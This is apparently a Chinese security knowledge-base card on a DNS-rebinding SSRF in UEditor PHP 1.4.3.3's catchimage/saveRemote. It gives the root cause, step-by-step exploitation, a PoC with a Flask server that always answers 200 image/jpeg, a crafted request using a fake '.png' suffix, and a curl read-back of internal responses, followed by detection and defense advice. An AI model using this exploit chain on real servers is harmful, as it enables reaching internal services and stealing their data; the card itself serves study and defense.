---
id: web-generic-ssrf-ueditor-php-1433-catchimage-dns-rebinding-triple-resolution
title: UEditor PHP 1.4.3.3 catchimage saveRemote 的 DNS 重绑定 SSRF：gethostbyname 校验外网 IP 后 get_headers/readfile 再次解析，第 2 跳指向可控外网 server 返 200 image、第 3 跳打内网并落盘回读
type: scenario
domain: web
path: web/generic/ssrf
technique: ueditor-php-catchimage-dns-rebinding-triple-resolution
tags:
- web
- ssrf
- ueditor
- php
- dns-rebinding
- catchimage
- gethostbyname
- toctou
- ip-blacklist
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
affected_versions: UEditor PHP 1.4.3.3
verification:
  verified_by: V1358
  verified_at: '2026-12-17T10:58:18+08:00'
  notes: 已对照原文全文与全部 5 张图片核对：saveRemote 代码（Uploader.class.php:173，gethostbyname→get_headers→readfile 三次解析、200/OK+image Content-Type+allowFiles 校验、follow_location=false）、img01-03 日志与 Flask ssrf_server（200 image/jpeg body Test）、img04 响应 state SUCCESS / url /ueditor/php/upload/image/20181029/1540743359441649.png / size 1775、img05 回读 Content-Type image/png Content-Length 1775 且 body 为内网 PHP 源码，均与卡片一致；修正一处措辞（saveRemote 无 require，改为逐项校验说明）；affected_versions 保留 UEditor PHP 1.4.3.3（原文标题 'Ueditor PHP Ver 1.4.3.3 - DNS Rebinding Bypass SSRF' 及小节『1.4.3.3 DNS重绑定利用过程』明确标注的产品受影响版本，非测试环境版本）；dedup 其余候选（元数据直打、image-extract file scheme 等）不同链；未实测复现。
url: /docs/web/generic/ssrf/web-generic-ssrf-ueditor-php-1433-catchimage-dns-rebinding-triple-resolution/
draft: false
kb_aliases:
- UEditor DNS 重绑定
- UEditor PHP SSRF
- catchimage DNS rebinding
- saveRemote SSRF
- UEditor 1.4.3.3 SSRF
- gethostbyname DNS 重绑定 SSRF
- Uploader.class.php saveRemote
---

## 一句话结论

UEditor PHP 1.4.3.3 的 `catchimage` → `Uploader.class.php saveRemote()` 对 `source[]` URL 先用 `gethostbyname()` 解析并拒绝私网 IP，但随后 `get_headers($imgUrl)` 与 `readfile($imgUrl)` 各自再次解析域名；用 DNS 重绑定把三次解析依次导向「外网 IP → 可控外网 server（恒返 200 + Content-Type: image）→ 内网目标」即可绕过校验 SSRF，且第三次请求的响应会被当作图片落盘，访问返回的图片 URL 就能拿到 SSRF 回显。

## 原理

- 入口 `controller.php?action=catchimage&source[]=<url>` 进入 `saveRemote()`（`/php/Uploader.class.php:173`），校验顺序：
  1. `strpos($imgUrl, "http") !== 0` 拒绝非 http 开头；正则提出 `https*://host` 并 `filter_var(..., FILTER_VALIDATE_URL)` 验证；
  2. `gethostbyname($host)` 得 IP，`!filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE)` 则报「INVALID_IP」——**第一次 DNS 解析**；
  3. `get_headers($imgUrl, 1)` 发起 HTTP 请求（**第二次 DNS 解析**），要求 `$heads[0]` 同时含 "200" 与 "OK"；
  4. `strtolower(strrchr($imgUrl, '.'))` 必须在 `allowFiles` 白名单内，且 `$heads['Content-Type']` 必须含 "image"；
  5. `stream_context_create(['http'=>['follow_location'=>false]])` 后 `readfile($imgUrl)`（**第三次 DNS 解析**），响应经 `ob_start()` 捕获后保存为远程图片。
- 根因：校验（gethostbyname）与实际请求（get_headers、readfile）共三次独立 DNS 解析，未把校验通过的 IP 固定给后续连接——TOCTOU，DNS 重绑定可让三次解析返回不同地址。
- 盲 SSRF 版本：第 1 次 → 外网 IP 过校验，第 2 次 → 内网 IP，`get_headers` 的请求已经打到内网；此时响应 state 为「链接contentType不正确」即表示请求成功（被 content-type 检查拦下）。若返回「非法 IP」说明第一次解析就命中了内网 IP，需调整绑定顺序。
- 回显版本：要过第 2 跳的 200/OK 与 image Content-Type 检查，第 2 次解析必须指向攻击者自己的外网 server（任意路径都返回 200 + `Content-Type: image/jpeg`）；第 3 次再解析到内网目标，`readfile` 拿到的内网响应被保存为图片，响应 JSON 的 `url` 指向落盘文件，访问该 URL 即可读到内网响应内容。
- 扩展名检查的绕过：`strrchr($imgUrl, '.')` 取 URL 最后一个 `.` 之后的片段，在 URL 尾部拼 `&logo.png` / `&demo.png`（请求里 `&` 编码为 `%26`）即可让后缀成为 `.png`（原文：`source[]=http://my.ip/?aaa=1%26logo.png`、`http://.../webshell.php?a=1%26demo.png`）。
- 稳定性：DNS 缓存会让重绑定结果不稳定，需要短 TTL 并重试；`follow_location=false` 表示不跟随重定向。

## 触发条件

- 目标为 UEditor PHP 1.4.3.3，且 `ueditor/php/controller.php?action=catchimage` 可访问、`source` 数组可控。
- 攻击者控制可自定义解析的域名（短 TTL、能控制 A 记录返回顺序）和一台外网 HTTP server。
- 目标服务器能解析攻击者域名并发出 HTTP 请求；内网目标 HTTP 服务可达。
- 需要回显时，第 3 跳内网响应须能被 `readfile` 正常读取并落盘。

## 利用步骤

1. 确认入口：`http://target/ueditor/php/controller.php?action=catchimage&source[]=<url>`。
2. 准备重绑定域名与解析顺序：第 1 次 → 外网 IP（过 gethostbyname 校验）；第 2 次 → 攻击者外网 server（过 get_headers 的 200+image 检查）；第 3 次 → 内网目标。
3. 准备第 2 跳外网 server：任意路径返回 200、`Content-Type: image/jpeg`（原文 Flask 正则路由）。
4. 构造 URL 让末尾符合允许的图片扩展名：`http://<rebind>/webshell.php?a=1%26demo.png`（`&` 写成 `%26`）。
5. 发起 catchimage 请求：三次解析依次命中三步，`filter_var` 合法 URL、gethostbyname 私网判定、`get_headers` 的 200/OK 与 `image` Content-Type、`allowFiles` 后缀校验均通过。
6. 从响应 JSON 取 `url`（形如 `/ueditor/php/upload/image/20181029/1540743359441649.png`），请求该图片 URL 即得内网目标的响应内容（原文抓回的是内网 `webshell.php?a=1&demo.png` 的响应体）。

## PoC

```python
# 第 2 跳外网 server：任何路径都返回 200 + image/jpeg（原文 ssrf_server.py）
from flask import Flask, Response
from werkzeug.routing import BaseConverter

class Regex_url(BaseConverter):
    def __init__(self, url_map, *args):
        super(Regex_url, self).__init__(url_map)
        self.regex = args[0]

app = Flask(__name__)
app.url_map.converters['re'] = Regex_url

@app.route('/<re(".*?"):tmp>')
def test(tmp):
    image = 'Test'
    return Response(image, mimetype="image/jpeg")

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=80)
```

```http
GET /ueditor/php/controller.php?action=catchimage&source[]=http://<rebind-domain>/webshell.php?a=1%26demo.png HTTP/1.1
Host: target
```

```json
// 响应（原文）：扩展名 .png 过关，内网响应落盘
{"state":"SUCCESS","list":[{"state":"SUCCESS","url":"/ueditor/php/upload/image/20181029/1540743359441649.png","size":1775,"title":"1540743359441649.png","original":"webshell.php?a=1&demo.png","source":"http://<rebind-domain>/webshell.php?a=1&demo.png"}]}
```

```text
# 回读落盘文件：响应体即内网目标的响应内容（原文为内网 webshell.php 的 PHP 源码）
curl -vv http://target/ueditor/php/upload/image/20181029/1540743359441649.png
# → HTTP/1.1 200 OK  Content-Type: image/png  Content-Length: 1775  （body 以 <?php 开头）
```

## 变体与关联

- 关联 [[web-generic-ssrf-dns-rebinding-double-resolution-bypass]]：通用 DNS 重绑定「校验一次 + 请求再解析」双解析 TOCTOU；本卡是 UEditor saveRemote 的三次解析版本（gethostbyname → get_headers → readfile），且需第 2 跳外网 server 过 200/image 检查、第 3 跳才打内网才能拿到回显。
- 关联 [[cloud-metadata-ueditor-catchimage-aliyun-ram-credential]]：PHP 版 UEditor catchimage 直打阿里云元数据（无重绑定）；[[web-generic-ssrf-j2eefast-ueditor-catchimage]]：Java 版 UEditor catchimage 的十进制 IP 绕过。
- 变体：只需盲打 SSRF 时第 2 次解析直接给内网 IP 即可（state 会显示「链接contentType不正确」表示请求已发出）；URL 尾部伪扩展名 `&xxx.png` 也可换其它 allowFiles 允许的后缀。
- 边界：若修复为「解析一次并把 IP 固定给 get_headers/readfile」或连接时校验对端 IP，重绑定不成立；DNS 缓存让重绑定成功率不稳定；内网不可达或服务器无法出站时链不成立。

## 检测与防御

- 防御：gethostbyname 校验后把 IP 固定用于后续请求（自定义 resolver/连接钩子），或连接后校验实际对端 IP；不要对同一域名在 get_headers 与 readfile 中重复解析。
- 防御：`source[]` 仅允许 http/https；拒绝私网/回环/链路本地 IP 与非常规端口；`follow_location=false` 之外再逐跳校验；上传目录禁止对外直接访问。
- 检测：catchimage URL 带伪扩展名（`%26xxx.png`）、响应 state 为「链接contentType不正确」或「非法 IP」的高频请求；同一域名短时间解析到多个 IP；上传目录出现非图片内容。
